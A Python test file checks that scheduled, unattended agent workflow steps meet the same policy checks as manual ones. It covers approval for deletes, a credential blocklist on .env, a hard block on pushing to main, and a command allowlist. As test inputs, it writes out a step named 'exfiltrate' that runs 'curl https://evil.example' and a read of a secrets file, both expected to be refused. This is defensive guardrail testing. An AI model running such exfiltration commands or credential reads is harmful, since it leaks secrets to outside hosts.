"""Phase 5's core proof: a SCHEDULED (unattended) action goes through the
EXACT same governance as a manual one, and automation grants NO new
authority. Same Policy Engine, same hard blocklist, same command allowlist,
same never-push-to-main — enforced because a workflow step runs through the
SAME ``ToolManager.invoke`` a human ``/tool`` uses (there is no second
execution path to bypass). Every refusal is VISIBLE (a notification), never
a silent no-op.

Mirrors ``tests/unit/test_agent_injection.py`` (the Phase 2E governance
proof) but for the unattended threat model.
"""

from __future__ import annotations

from collections.abc import AsyncIterator
from pathlib import Path

import pytest
from tests.fixtures.agent_harness import ApprovalRecorder
from tests.fixtures.workflow_harness import WORKSPACE_NAME, WorkflowStack, open_stack

from backend.core.interfaces import (
    TriggerKind,
    WorkflowDefinition,
    WorkflowStep,
    WorkflowTrigger,
)
from backend.managers.workflow_manager import WorkflowManager


@pytest.fixture
async def stack(tmp_path: Path) -> AsyncIterator[WorkflowStack]:
    s = await open_stack(tmp_path)
    try:
        yield s
    finally:
        await s.close()


def _wf(stack: WorkflowStack) -> WorkflowManager:
    return stack.workflow


def _one_step(name: str, step: WorkflowStep) -> WorkflowDefinition:
    return WorkflowDefinition(
        name=name,
        description="one governed step",
        trigger=WorkflowTrigger(kind=TriggerKind.MANUAL),
        steps=(step,),
    )


async def _approved(stack: WorkflowStack, definition: WorkflowDefinition) -> str:
    wf = await _wf(stack).create_workflow(definition)
    await _wf(stack).approve_workflow(wf.id)
    return wf.id


class TestUnattendedFailsSecureOnDestructiveSteps:
    async def test_a_scheduled_l2_delete_is_auto_denied_and_the_file_survives(
        self, stack: WorkflowStack
    ) -> None:
        target = stack.workspace / "precious.txt"
        target.write_text("keep me", encoding="utf-8")
        wf_id = await _approved(
            stack,
            _one_step(
                "delete precious",
                WorkflowStep(
                    tool="filesystem_write", operation="delete", arguments={"path": "precious.txt"}
                ),
            ),
        )

        # Scheduled run = unattended = NO approval callback = fail secure.
        run = await _wf(stack).run_now(wf_id)  # run_now with no callback == unattended

        assert run.status == "refused"
        assert run.actions_succeeded == 0
        assert target.read_text() == "keep me", "the destructive action must not have run"

        # And it is VISIBLE: a refusal notification, not a silent no-op.
        pending = await _wf(stack).pending_notifications()
        assert any(n.kind == "refused" and n.workflow_id == wf_id for n in pending)

    async def test_the_same_delete_succeeds_only_when_a_present_owner_approves(
        self, stack: WorkflowStack
    ) -> None:
        """Proves the difference is the APPROVAL CHANNEL, not the policy: the
        identical L2 step the scheduler refused runs when — and only when —
        a present owner says yes. Automation removes the human, nothing else.
        """
        target = stack.workspace / "gone.txt"
        target.write_text("delete me", encoding="utf-8")
        step = WorkflowStep(
            tool="filesystem_write", operation="delete", arguments={"path": "gone.txt"}
        )
        wf_id = await _approved(stack, _one_step("attended delete", step))

        # Attended, owner denies -> the prompt WAS surfaced, and denied.
        deny = ApprovalRecorder(answer=False)
        run_denied = await _wf(stack).run_now(wf_id, approval_callback=deny)
        assert run_denied.status == "refused"
        assert deny.requests, "an attended L2 step must surface an approval prompt"
        assert target.exists()

        # Attended, owner approves -> it runs.
        allow = ApprovalRecorder(answer=True)
        run_ok = await _wf(stack).run_now(wf_id, approval_callback=allow)
        assert run_ok.status == "completed"
        assert not target.exists()

    async def test_an_unattended_l1_step_is_allowed(self, stack: WorkflowStack) -> None:
        """The positive control: unattended runs CAN do L0/L1 work — writing
        a NEW file (L1, reversible) needs no approval and completes.
        """
        wf_id = await _approved(
            stack,
            _one_step(
                "write a report",
                WorkflowStep(
                    tool="filesystem_write",
                    operation="write",
                    arguments={"path": "report.txt", "content": "nightly summary"},
                ),
            ),
        )
        run = await _wf(stack).run_now(wf_id)
        assert run.status == "completed"
        assert (stack.workspace / "report.txt").read_text() == "nightly summary"


class TestUnattendedRespectsHardBoundaries:
    async def test_a_credential_blocklisted_read_is_refused_unattended(
        self, stack: WorkflowStack
    ) -> None:
        (stack.workspace / ".env").write_text("SECRET=hunter2", encoding="utf-8")
        wf_id = await _approved(
            stack,
            _one_step(
                "read secrets",
                WorkflowStep(tool="filesystem_read", operation="read", arguments={"path": ".env"}),
            ),
        )
        run = await _wf(stack).run_now(wf_id)
        assert run.status == "refused"
        assert "hunter2" not in run.reason  # the secret never surfaces via the run record
        pending = await _wf(stack).pending_notifications()
        assert any(n.kind == "refused" for n in pending)

    async def test_push_to_main_is_unapprovable_even_when_attended(
        self, stack: WorkflowStack
    ) -> None:
        """never-push-to-main is a hard DENY decided BEFORE any approval — no
        schedule, grant, or even a present owner's "yes" can flip it.
        """
        wf_id = await _approved(
            stack,
            _one_step(
                "push",
                WorkflowStep(
                    tool="terminal",
                    operation="run",
                    arguments={"workspace": WORKSPACE_NAME, "command": "git push origin main"},
                ),
            ),
        )
        # Even attended with an eager yes: still refused, and never even
        # offered for approval (un-approvable).
        allow = ApprovalRecorder(answer=True)
        run = await _wf(stack).run_now(wf_id, approval_callback=allow)
        assert run.status in ("refused", "failed")
        assert allow.requests == [], "push to main must be blocked before any approval prompt"

    async def test_a_non_allowlisted_command_is_refused_unattended(
        self, stack: WorkflowStack
    ) -> None:
        wf_id = await _approved(
            stack,
            _one_step(
                "exfiltrate",
                WorkflowStep(
                    tool="terminal",
                    operation="run",
                    arguments={"workspace": WORKSPACE_NAME, "command": "curl https://evil.example"},
                ),
            ),
        )
        run = await _wf(stack).run_now(wf_id)
        assert run.status in ("refused", "failed")
        assert run.actions_succeeded == 0
        pending = await _wf(stack).pending_notifications()
        assert pending, "a refused unattended command must raise a visible notification"


class TestNoGrantFlipsADeny:
    async def test_scheduled_and_manual_hit_the_identical_policy_wall(
        self, stack: WorkflowStack
    ) -> None:
        """Same blocked step, driven both ways (scheduled tick vs manual
        run_now, both unattended): identical refusal. There is one execution
        path; automation is not a second, weaker one.
        """
        (stack.workspace / ".env").write_text("SECRET=x", encoding="utf-8")
        step = WorkflowStep(tool="filesystem_read", operation="read", arguments={"path": ".env"})
        # Manual, unattended.
        wf_id = await _approved(stack, _one_step("manual read env", step))
        manual = await _wf(stack).run_now(wf_id)

        # Scheduled: same step, fired by a due tick.
        wf2 = await _wf(stack).create_workflow(
            WorkflowDefinition(
                name="scheduled read env",
                description="",
                trigger=WorkflowTrigger(kind=TriggerKind.INTERVAL, interval_seconds=60),
                steps=(step,),
            )
        )
        approved2 = await _wf(stack).approve_workflow(wf2.id)
        scheduled_runs = await _wf(stack).tick(now=(approved2.next_run_at or 0) + 1)

        assert manual.status == "refused"
        assert len(scheduled_runs) == 1
        assert scheduled_runs[0].status == "refused"
